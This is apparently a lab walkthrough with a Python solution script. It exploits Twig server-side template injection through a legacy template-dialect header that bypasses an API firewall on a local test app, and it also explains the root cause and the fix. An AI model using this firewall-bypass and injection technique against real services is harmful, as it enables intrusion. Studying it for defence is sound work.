# Walkthrough: Partner messages v3 (REST-VH-01)

**Engine:** Twig 3.31.1 on PHP 8.3.37 (worker `api-vh-dialect`) · **Account:** `tom.becker` ·
**API:** REST v3 (preview), `http://127.0.0.1:8580/api/v3`

The lab page shows two numbers, for example **4817** and **2903**. The goal is a partner message that contains
their product, 13983751, computed by the server.

## 1. The v3 route and its firewall

Sign in as `tom.becker`, copy the key from **My account → API access** and keep it in a variable:

```bash
export KEY=<your key from /account>
curl -s http://127.0.0.1:8580/api/v3 -H "X-API-Key: $KEY"
```

```json
{"authentication":"X-API-Key header or Authorization: Bearer <key>","documentation":"/api/v3/openapi.json","name":"NexaFlow API","notes":"v3 is in preview for partner integrations. Requests pass the API firewall first.","version":"3.0-preview"}
```

The v3 document lists `/notifications/dry-run`, `/partner/messages/render` and `/routing/rules:test`. A partner
message with merge tags renders as documented:

```bash
curl -s http://127.0.0.1:8580/api/v3/partner/messages/render -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
  -d '{"template":"invoice-issued","body":"Hi {customer.first_name}, invoice {invoice.number} is ready."}' | jq -r .html | grep -o '<p>.*</p>'
# <p>Hi Harry, invoice INV-2026-0162 is ready.</p>
```

Template syntax is refused before anything is rendered, and the answer names the firewall rule:

```bash
for body in '{{ 7*7 }}' '{% if 1 %}x{% endif %}' '{# x #}' 'Hi ｛｛ 7*7 ｝｝'; do
  curl -s -o /dev/null -w "%{http_code} %header{x-firewall-rule}\n" http://127.0.0.1:8580/api/v3/partner/messages/render \
    -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d "{\"template\":\"invoice-issued\",\"body\":\"$body\"}"
done
```

```
403 PM-1001
403 PM-1002
403 PM-1003
403 PM-1001
```

The firewall normalises Unicode (NFKC turns the full-width braces back into `{{`), decodes XML character
references and form fields, and refuses values over 240 characters (`PM-LEN`). `{{`, `{%` and `{#` cannot be sent
in any format.

## 2. What the retired version still documents

The Developers page lists three documents. v1 is retired, but its document is still served, and its partner
route describes a header the v3 document does not mention:

```bash
curl -s http://127.0.0.1:8580/api/v1/openapi.json | jq -r '.paths["/partner/messages/render"].post.description'
```

```
Renders a message template for a partner channel with the partner's own subject and body. Replaced by POST /api/v3/partner/messages/render. Partners whose templates were written for the 2019 partner template engine send them unchanged with X-Template-Dialect: legacy: in that dialect values are written [[ customer.first_name ]] and logic [% if ... %] ... [% endif %].
```

v3 still honours it:

```bash
curl -s http://127.0.0.1:8580/api/v3/partner/messages/render -H "X-API-Key: $KEY" -H "X-Template-Dialect: legacy" \
  -H "Content-Type: application/json" -d '{"template":"invoice-issued","body":"Hi [[ customer.first_name ]]"}' | jq -r '.dialect, .html' | grep -o -E '^legacy|<p>.*</p>'
# legacy
# <p>Hi Harry</p>
```

## 3. Which engine is behind the legacy dialect

`[[ … ]]` is not on the firewall's list. Fingerprint what evaluates it:

```bash
curl -s http://127.0.0.1:8580/api/v3/partner/messages/render -H "X-API-Key: $KEY" -H "X-Template-Dialect: legacy" \
  -H "Content-Type: application/json" -d "{\"template\":\"invoice-issued\",\"body\":\"[[ 7*'7' ]] [[ _self ]]\"}" | jq -r .html | grep -o '<p>.*</p>'
# <p>49 body (string template 3eeebf6a7160410963a46f25b23388b4)</p>

curl -s http://127.0.0.1:8580/api/v3/partner/messages/render -H "X-API-Key: $KEY" -H "X-Template-Dialect: legacy" \
  -H "Content-Type: application/json" -d '{"template":"invoice-issued","body":"[[ 7* ]]"}'
# {"error":{"code":"render_failed","message":"Template error: Unexpected token \"end of print statement\" of value \"\" (line 1)."}}
```

`7*'7'` is 49 (Jinja2 would repeat the string), `_self` is a string template and the error wording is Twig's: the
legacy dialect is Twig with its lexer switched to `[[ ]]`, `[% %]` and `[# #]`.

## 4. The product

```bash
curl -s http://127.0.0.1:8580/api/v3/partner/messages/render -H "X-API-Key: $KEY" -H "X-Template-Dialect: legacy" \
  -H "Content-Type: application/json" -d '{"template":"invoice-issued","body":"Ref [[ 4817*2903 ]]"}' | jq -r .html | grep -o '<p>.*</p>'
# <p>Ref 13983751</p>
```

Use the two numbers from your lab page. The message contains the product, the request does not, and the lab
page reports *The server computed 4817 × 2903 = 13983751 in the partner_message.render response*.

## 5. Why it works

`render_partner_message()` screens every decoded value with the partner rule set (`PM-1001` to `PM-1003`, 240
characters) and hands the body and the dialect to `api-vh-dialect`. There, `vulnerableRender()` compiles legacy
messages with `new Lexer($twig, LEGACY_SYNTAX)` and `createTemplate($body)->render()`: partner text is a Twig
template, only with other delimiters. A denylist of delimiters does not stop a template engine whose syntax can be
configured from the request.

## 6. The fix

On the patched build the same request returns the text unchanged:

```
<p>Hi Harry, [[ 7*&apos;7&apos; ]] [[ 4817*2903 ]]</p>
```

`secureRender()` compiles nothing in either dialect: the documented merge tags (`{customer.first_name}` or, in the
legacy dialect, `[[ customer.first_name ]]`) are replaced by value and everything else stays literal text. The
firewall and the header are unchanged, and legitimate legacy templates still render.

## 7. The solution script

`solution.py` (Python 3 standard library) signs in, reads the v1 document, confirms the firewall and the engine
and sends the product expression. Pass the two numbers from the lab page:

```bash
python3 solution.py --app http://127.0.0.1:8580 --operands 4817 2903
```

```
[0] signed in as tom.becker; API key nfk_eac5…
[1] v1 OpenAPI: X-Template-Dialect = ['standard', 'legacy']  (standard (default) or legacy, for templates made for the 2019 partner template engine.)
[2] standard delimiters: 403 PM-1001
[3] legacy dialect evaluates [[ 7*'7' ]] = 49: Twig
[4] the message shows Ref 13983751
OBJECTIVE: the server computed 4817 x 2903 = 13983751
```

On the patched build it stops with `BLOCKED at step 3: the legacy dialect does not evaluate expressions` and exits
with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-VH-01 Partner messages v3: a dialect header behind the firewall. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4821 7356

--operands are the two numbers the lab page shows (they change at every reset). The script finds the dialect
header in the v1 OpenAPI document, shows the API firewall refusing the standard delimiters, fingerprints the
legacy dialect as Twig and makes the server compute the designated product. Python 3 standard library only.
Exit status 0: the product was computed by the server; 1: a step was blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

MESSAGE = "/api/v3/partner/messages/render"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def solve(args) -> str:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The retired v1 document still describes the header partners' old templates need.
    v1 = nf.api("GET", "/api/v1/openapi.json").json()
    header = next(p for p in v1["paths"]["/partner/messages/render"]["post"]["parameters"]
                  if p["name"] == "X-Template-Dialect")
    print(f"[1] v1 OpenAPI: {header['name']} = {header['schema']['enum']}  ({header['description']})")

    # 2. The v3 firewall refuses the standard delimiters in every decoded value.
    blocked = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": "{{ 7*7 }}"})
    print(f"[2] standard delimiters: {blocked.status} {blocked.headers.get('X-Firewall-Rule')}")

    # 3. The legacy dialect: [[ … ]] is evaluated, and 7*'7' = 49 says Twig (Jinja2 would repeat the string).
    legacy = {"X-Template-Dialect": "legacy"}
    probe = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": "Probe [[ 7*'7' ]] end"}, legacy)
    if probe.status != 200 or "Probe 49 end" not in probe.json()["html"]:
        raise Blocked("step 3: the legacy dialect does not evaluate expressions "
                      f"({probe.status}: {probe.text[:200]})")
    print("[3] legacy dialect evaluates [[ 7*'7' ]] = 49: Twig")

    # 4. The designated product, computed by the server.
    result = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": f"Ref [[ {a}*{b} ]]"}, legacy)
    if result.status != 200 or f"Ref {a * b}" not in result.json()["html"]:
        raise Blocked(f"step 4: the product was not computed ({result.status}: {result.text[:200]})")
    print(f"[4] the message shows Ref {a * b}")
    return str(a * b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
